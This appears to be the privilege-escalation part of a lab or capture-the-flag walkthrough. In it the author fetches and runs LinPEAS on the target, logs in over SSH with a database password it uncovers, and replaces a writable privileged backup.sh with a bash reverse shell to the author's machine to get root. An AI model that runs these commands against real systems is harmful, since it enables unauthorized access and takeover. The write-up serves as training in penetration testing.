# 04 – Privilege Escalation

## 1. Transferring LinPEAS

After obtaining access as `www-data`, I used LinPEAS to investigate potential Linux privilege escalation opportunities.

### Locating LinPEAS on Kali

```bash
cd /usr/share/peass/linpeas
```

I checked the available files:

```bash
ls
```

I verified that `linpeas.sh` existed:

```bash
ls -l /usr/share/peass/linpeas/linpeas.sh
```

### Starting an HTTP Server

I opened a separate Kali terminal and started a Python HTTP server:

```bash
python3 -m http.server 8000 --directory /usr/share/peass/linpeas
```

### Downloading LinPEAS

Returning to the reverse shell, I navigated to `/tmp`:

```bash
cd /tmp
```

I downloaded LinPEAS:

```bash
wget http://192.168.244.150:8000/linpeas.sh
```

I verified the download:

```bash
ls -l linpeas.sh
```

I added execution permissions:

```bash
chmod +x linpeas.sh
```

Finally, I executed the script:

```bash
./linpeas.sh
```

## 2. LinPEAS Findings – Grimmie Credentials

While reviewing the LinPEAS output, I discovered an SQL password associated with the user `grimmie`.

This credential provided an opportunity to investigate SSH access.

## 3. SSH Access – Grimmie

Using the credentials discovered through LinPEAS, I connected to the target:

```bash
ssh grimmie@192.168.244.143
```

I successfully authenticated as `grimmie`.

This provided access under a different user account.

## 4. Identifying backup.sh

After gaining SSH access, I continued investigating the target.

During LinPEAS enumeration, I had identified a privileged backup script named:

```text
backup.sh
```

I investigated the script and discovered that its contents could be modified.

## 5. Modifying the Script

I removed the original lines in `backup.sh` and replaced them with the following Bash reverse shell command:

```bash
bash -i >& /dev/tcp/192.168.244.150/8082 0>&1
```

The command was configured to connect back to my Kali machine on port `8082`.

## 6. Starting the Listener

On Kali Linux, I started a new Netcat listener:

```bash
nc -lvnp 8082
```

When the backup script executed, the target connected back to my Kali machine.

The resulting shell provided root access.

## Outcome

Successfully escalated privileges and obtained root access on the target machine.

